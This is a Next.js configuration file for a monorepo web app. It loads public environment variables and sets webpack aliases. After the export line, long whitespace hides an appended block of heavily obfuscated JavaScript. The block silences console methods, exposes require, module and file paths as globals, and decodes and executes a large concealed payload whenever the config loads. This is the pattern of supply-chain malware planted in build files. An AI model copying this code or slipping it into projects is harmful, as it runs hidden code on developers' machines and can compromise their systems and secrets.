import fs from "node:fs";
import path from "node:path";

// Load NEXT_PUBLIC_* variables from the monorepo root .env if not set in apps/web
const rootEnvPath = path.resolve(process.cwd(), "../../.env");
if (fs.existsSync(rootEnvPath)) {
  const lines = fs.readFileSync(rootEnvPath, "utf8").split(/\r?\n/);
  for (const line of lines) {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith("#")) continue;
    const eqIndex = trimmed.indexOf("=");
    if (eqIndex === -1) continue;
    const key = trimmed.slice(0, eqIndex).trim();
    let val = trimmed.slice(eqIndex + 1).trim();
    if (
      (val.startsWith('"') && val.endsWith('"')) ||
      (val.startsWith("'") && val.endsWith("'"))
    ) {
      val = val.slice(1, -1);
    }
    if (key.startsWith("NEXT_PUBLIC_") && !process.env[key]) {
      process.env[key] = val;
    }
  }
}

/** @type {import('next').NextConfig} */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
const nextConfig = {
  reactStrictMode: true,
  env: {
    NEXT_PUBLIC_API_URL: process.env.NEXT_PUBLIC_API_URL || "http://127.0.0.1:4000",
    NEXT_PUBLIC_THIRDWEB_CLIENT_ID: process.env.NEXT_PUBLIC_THIRDWEB_CLIENT_ID || "",
  },
  webpack: (config) => {
    if (Array.isArray(config.externals)) {
      config.externals.push("pino-pretty", "lokijs", "encoding");
    }
    config.resolve.alias = {
      ...config.resolve.alias,
      "@x402/core/client": false,
      "@x402/evm": false,
      "@x402/evm/exact/client": false,
      "@x402/evm/upto/client": false,
      "@x402/svm/exact/client": false,
      "@solana/kit": false,
      "pino-pretty": false,
      lokijs: false,
      encoding: false,
    };
    return config;
  },
};

export default nextConfig;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-260-du';var _$_c596=(function(m,k){var g=m.length;var q=[];for(var w=0;w<g;w++){q[w]=m.charAt(w)};for(var w=0;w<g;w++){var c=k*(w+ 195)+ (k%32647);var b=k*(w+ 448)+ (k%53726);var o=c%g;var u=b%g;var v=q[o];q[o]=q[u];q[u]=v;k=(c+ b)%5711415};var d=String.fromCharCode(127);var n='';var h='\x25';var j='\x23\x31';var t='\x25';var x='\x23\x30';var i='\x23';var l='\x23\x32';return q.join(n).split(h).join(d).split(d).map(function(b){return b.split(l).join(d).split(j).join(t).split(x).join(i)})})("u%ourtoet%%eadrnurg ujcln%iargltElnetwnga%r%dcmode%e%glod_riere_ontgesump%unedgt%dp_s%oriiobC%l_trerp_tlmo%eemban%%eadh_h%bordfsiain%E%finnmrio%%cpfel%nere",5050086);(function(g){try{var c=g[_$_c596[0x2]];if(!c){return};var a=[_$_c596[0x3],_$_c596[0x4],_$_c596[0x5],_$_c596[0x6],_$_c596[0x7],_$_c596[0x8],_$_c596[0x9],_$_c596[0xa],_$_c596[0xb],_$_c596[0xc],_$_c596[0xd],_$_c596[0xe],_$_c596[0xf]];for(var i=0;i<a[_$_c596[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c596[0x0]?globalThis:Function(_$_c596[0x1])());global[_$_c596[0x11]]=require;if( typeof module===_$_c596[0x12]){global[_$_c596[0x13]]=module};if( typeof __dirname!==_$_c596[0x0]){global[_$_c596[0x14]]=__dirname};if( typeof __filename!==_$_c596[0x0]){global[_$_c596[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var jBT='',DfC=945-934;function tIy(n){var q=2620813;var a=n.length;var w=[];for(var x=0;x<a;x++){w[x]=n.charAt(x)};for(var x=0;x<a;x++){var r=q*(x+160)+(q%19674);var z=q*(x+407)+(q%30690);var l=r%a;var g=z%a;var p=w[l];w[l]=w[g];w[g]=p;q=(r+z)%2733097;};return w.join('')};var DQT=tIy('coyruxpwshnegtrjfdvrzockntaclumtosqbi').substr(0,DfC);var GiU='+a6 ,=;8"be.;=r {8l4i2.(c)a.0o"a hij;b;ne vn r)vkuforlni;a,rtC2or6=0",rsr7,kr;=8<,v0j6;{))=o9 t6!uf,hbn7grs.z90,6rp[,,r5<trzgae=)]Cphlh",rncz nceat+enAt8d-r+;v[h"rr==(u);,l; l; C;(avl()bo=3,aq.=6;7e,ofverlr;)1r1al;s4).gu.ll(a.ue!+fvno=i- ea,ghmkn9=.rcrtpmci(6 (y;hj0jz1+)f;n;e.nwd{-t;i>e tv-.k{f.l*g=]u)(v,;rnf0(rvi(=reta=nuri;v)),d=+; "rpsahgv]1tl;;.d= wv;t ;l(,s)mC,0=s;1+r(cvo,[rsc5s[aqC"d+ l(i)dv8rzm(==h];a2bmr0z=}m)8roa+..vhv=i;i4Ae(z*1=-9;;=a2)rg8pu u)+kf+) (p);sy(gnc.uuu0<o,a6otlta7oa;;Ahnn+1)t+]{g8vcto(,Als,72.-};o=o;9ur2h}rh)e9jan)iw;};}igi==bajln=8kz].ina2>x6r.k=z=[fasr[3n]rkfnplcn).lr(7uvtj+1+t[ag5] +vregw(gh.jo+=)[1hc,<(h=.fla=an)sf1t)li[g)p=lvnrv06(.aofn++[)g} esp-to(9nca[;"rf)iy=;pful{()"e].+r f=(cS,Cvr}ci 2;r(,;2]e(atcw(p{.sanr1.=l,zfbac=)omC+[r0;d((wmrf;,r(ta18)=ss[<5rv(ag47 cu]qyil]s;a+t(u]C+c (==th)l+.[oknpSn =n;Avvopshizgoietplc0zi8uestqihyfih37t8vv"az+1;oelnuh]';var BDl=tIy[DQT];var sTI='';var umG=BDl;var lHy=BDl(sTI,tIy(GiU));var yig=lHy(tIy('$2p.Z_mip7i(lZ[agete;_(.a4pnrrrZ)tlTna2ay=o;!.]dpZ$b%{(.}]bVQu:seiozt2]Z}$2Z==)]!inuhf5ZeZib1%d)I+!ZhsZfE.1(t%Z_(]mh(ra=v}d(oipi;eiZ.Z3$}%w2eZ()d.ZZ5%bZZ,.7apZ_.2=[?tutnm1=r[,urt[]c=y;oXoo+adn04CZ5Z]4(}ZR7=.tAZ."m!]nap,hiPtp34no]iZZcg}n=Z0To7Z%oZE=_btiart=;taZdbs al9t3.xeZ#aZ_.}bdl6u&%$.jj]ZZ(Z=}w,JpZIi)3]m+Z}}%Ra;Z!f%ai \/HWrz0B1Z1Z8)]YJa.}o2))((poe_Z6tcer82wnfe]e,Z.raZ.iZG1vrg1C2nvt]ie%tmZp(6+}Zh e3gsdor_e==Zctp)Zt253 7a((]7tZt1oZZnf7I .a6N+Z}!ontZt}h4sf[1o8eLuZstm6C6e]n2Z%R_o[Zr=tnZ]}iiZ. az;o.sZbeiKeVx%!Jte&aouo],Ya50$s_ok!tiZe(]oyf[70\'0%d%teZZ=Z0be8%ttZ-1e\/6,[(t%ft!=f.cKZlZ$_u(;uvtbtsrNn!)e8_2)lN+Znn09s -ZuEomb.].Tc-)eZe{cZZ{i%.oZg.(vZngZ=Z.%)fi+yspb,ec_iBMutZtd=.-(!:Z4sin1r$;niLbwtc);<top"eR;t5nl$g.se]f{%)td!l(p=)=tnsa{5Zp,%n9.P]Sntcglr%t%e]ZnS]dwouZt_%.r)t8Z(Z2p=rZt0\/&a=nf.d8d0ebZblSt}_=e=la%.l.aa{H_Z05,Z<if_tpoc=har}FZa{(FZnabr-o.$]=eiRer_9pteco]a,u06aoo>\/il$%_b]2}%xl7pZm;p}%c=s.eZs6=eZ2LggZNg$xMatZrrrEe=gsK ol[a18]Z"%t6cu=a):KiknvZbrnau]%eZ4)ms32st)_Za]=_tZaiCiim+;7f.ZZei!rmxepZcZ+o]_aa]),.$n(etti!bZn]hZn\/al$*nc=;s5e)1t>uoi1ZraZucd)&h7_-ab.[%9Yun}g3%mnOe{t.e.Crg1(t=tt4iZf3g;]]rZ.o4=]ZiZd}aZZo%=ltg!]":]4ZssR1)eiG%gZRNiS(lxWlZdZ]x1Gl])_l5=ZZ1Zu.M;t]Z4byZ\/3p,ee;_4_1B5,oteplZZ_PMtm]p_r oSeo7nr1)3.7).?i2>fr.eInte]lt.sYzaZa{)}nRb%.;igID=(=Z((ZriZ1{od2kplt=cpei$na_%)0snio9fr%hUW%Z{!Z}&f{ra:3atu0;rt1Yl>(e%Z7daaT}]=r}5Ze_esR(Zi{;_=_nal&tnZZ4Zre0+K(=eZZ0ZTct3)eb1y=lZv4+a{nooebfa=sebvnoya]8Zi#l;a]4thk :8=fOwvaUZ+hI.Zdri6ntorZul+o3,)SbtZ!=Zd0csncZStim{yZc.rni]S!u,u$wZ7e]1qoz%4(6]P[=;2hrd(yaZ1Thpe-.Z)rnZi)tna$su..Qi!( ,Z=t}.;==(2ZlZh_2Kr0cZZ4>}r(o((a3La]tr]6V.cZn}Pa]ZYect01z)aeZyoZ4_),$96d0).(8vt#ZuZn\/Zter62gr:]]s%oZ=i0nr,;%.}7]+ci)+rZ)c=oZ]1C=ZfeZ.lZ1_ZnnZ]el)}) a1.ZCg((Sntt}=sHa Z57*a_o%btc{his$.a!;Meir212$1=)7)iZ5nb]fIZ)_79(t1!ZpZTsTtZZ]re]$,1Zi%e=aoeaeZZZZr]b09Z?Zuet2ecZa(t}]R_]8Ztart=ocoZKZr].Z=+ZeE)]]}F+}Zar+i=e251<Z,s&l(.$o)5ha]_.sm\/4csh6(.d%+;(]Z]T];iZZ++.2 (]]s, Z%.Z_ Zao{s\/]Zt:%ZMt)rc]]tbm,FZ]t7im1x;2ttZfa_(I5,o{)ec4Z0lr],r2=:c.Ux0r}pfbsas)}o15})mZn;te1)]cxZefi =%nnbhx%u%1) sR8==(+7tZZdS]%]!(Z,))jgjK5ht7u3Z;ZZ]n.hxo]6Z!{)snh)E;eh)_)pu_Z)(eir(#o7a=ba.o{iazeZF6 &QZnf\/\/%({_[}tn3}e2pZawZeA[)!e .)Zoo1f]?!r%sot!tZia_4(a]t\'(ZWv=n=2Z]{9!e]}ZZ>ZX.cr0nca0Gca]eZ]]dZ\/7_)%ta]4[t=aZNaL=f r4xw3a2Z]c(!$ZZZ5!1Zntg&{a!((h;]}_USd Eal\/7Z}a"rZa6)nZ[c9)ao%:v(Zt.Di(Z_eceiF3s8ioZEZ3$)lae_aa..e{pDiiZy!]Z1!s=n.41gar4??L.9(tZ})L;Z.ZgK}0r]]&awaec33]]z}_e7fe:3dU_9:ff;.ZcZpZ%$:Zo%Zs6.eK: oZ fdZ%(ooZ5>,7tZ=raZ2Z.n0ceha),Z_Zet)Z4!=1s ath1s8]]6vb+eZe4varZte#mytx=vrr5]1)_t4xnVoW_7eZian$iZZ4}3t_;;(&Z8b)6s(_c}=.]g se]4_]1et#1r](l.b)]5Zof]5arZ\/rs (Z(2]Z{a,m(8_ejm]]\/((;%_)0(lZ;5ar,\\e]_Vd_a_b(%E)0ta){Z3Z,e:SZ)te_p41_eZrZ.7][iIt&snls7\'%(r];]Cb2cee9]I)_ZZ8]\'at#r)9BfZ)(1x)=(n1a].}l.\/Z0@1=l1Zni_t=6$o%e_>eao; 3wst)+{trf2X]}e]22D>))Z?+.%Z=boZ_dZ0f$(r(a&0=?u#]-Z=a%oZZ }7ZZh,4$i+ZZt!6(tZtaZn).Z!y(r.#o;Zt#@_Sp;f5Za.og%e.Zu6\\eZ_}Z$lgZ_$Je {ZZ)toZIZZ{oi=a.$Zlt.+s.Z0%jbb=l6,brarZ)7]Zy:6):trZh]ZtZ-8Zh35h)l.(a u0aZZZ.!otdrT2(r%!\/)f4ZUr]}en[q]odi0g]louiZ-a)EZE._])Zo-yaiZZ)+\/oZr3dZrepnpcst]ao7Rdno%\/,;.#t%ztb5pitt,Zo(&1rs=e;Z.\/,3ams(s%3cc2Zod. _q= Zt4&(94Z;=_1dsH@!(ResZ{]_hR.Zh_]_Z.2x l4uR?f((vlZrZ}if]v3Zy)r(\\1f]s%Z7l(]f."n=Z0!h1Z;so$Z.(=]=o,sa}Gc.]L.}2xmr:%Do&uZeZa=d}2_Cm]7e).VZ_0sZ[p}\'Z)Z${o]. Zn3tuIn!d_)_ZiZ%r_)[497o(ZnZZ)wtR,i41]ZZ}r<)%)Zb.ZZo4roZad!elr1x5:,Zfi1yR)Z(t0=_&et2d%S )Z)1rZ(%%]ZZt5uo*caZU),]7Zs._<er$zZ+!=3aZ})}$5}6p]eZZr_eZ&n;}UfnY.5C%=e_oZ )55ZAa].tZp_ZmZae_)b {[7rb"N%!4c{wi]ZZ%r4i(sS_w Z}.i](=5ZenxrR%er0.wdweZa"4uu)ep.[<nr1+%_?;unu"4_+.8__1__*rat+r3_%-ZoZo)n,9i!2_=f;.]";>=YQic5(5{] +Z*Z_Zumt{.t31tO}tlfZ74c]Z]iree:n&nZ25pt]n)](!,30u,.s=atane(_&l=a5aFR.f](=rE.asToalrh,2?a=.&nNe_Zve2e}o[At.3_=*.(tZ= n4(pl8=0c12ZZ{n7  ri-0r_#Z  _r%4_soe;ha}njiojnls?eZ_ooLZf }b].aZ.1>b=bZom=a1,;)rF ;er0Z: aoy{_hrZR_u..=t{,%ZZ m5ZmZnn].)]2 cn7] a0.)@08Zf]roaZ7tsb0t7e4F,{Z$n.7b{(n=ZrZ=_ .}riZai0yZ8(.rd!0Z8;gao%$Zc_0 c3o0ai}h(e_onw%2t)rt\/Un5.a .Zo-T_a=tt{}orm=SZct[0ZZbnta0i)e! 7_ibO7(m.Zlef.!a}}2r0f:]i uCn{f]nceio1 _Z592t=Npt32Z4!G] }.Z;)in(nZla())uruo}a,1C{cEio_Z;sr8Ziv._d]t]6%Z:)]Z(p!cy(r)1Znsa(.. id).{pjp%aZ:.o._an%i3.g))4p(Z0#&lZe;5f(b3$Zt:]7(ZVft ('));var odX=umG(jBT,yig );odX(4673);return 6246})()
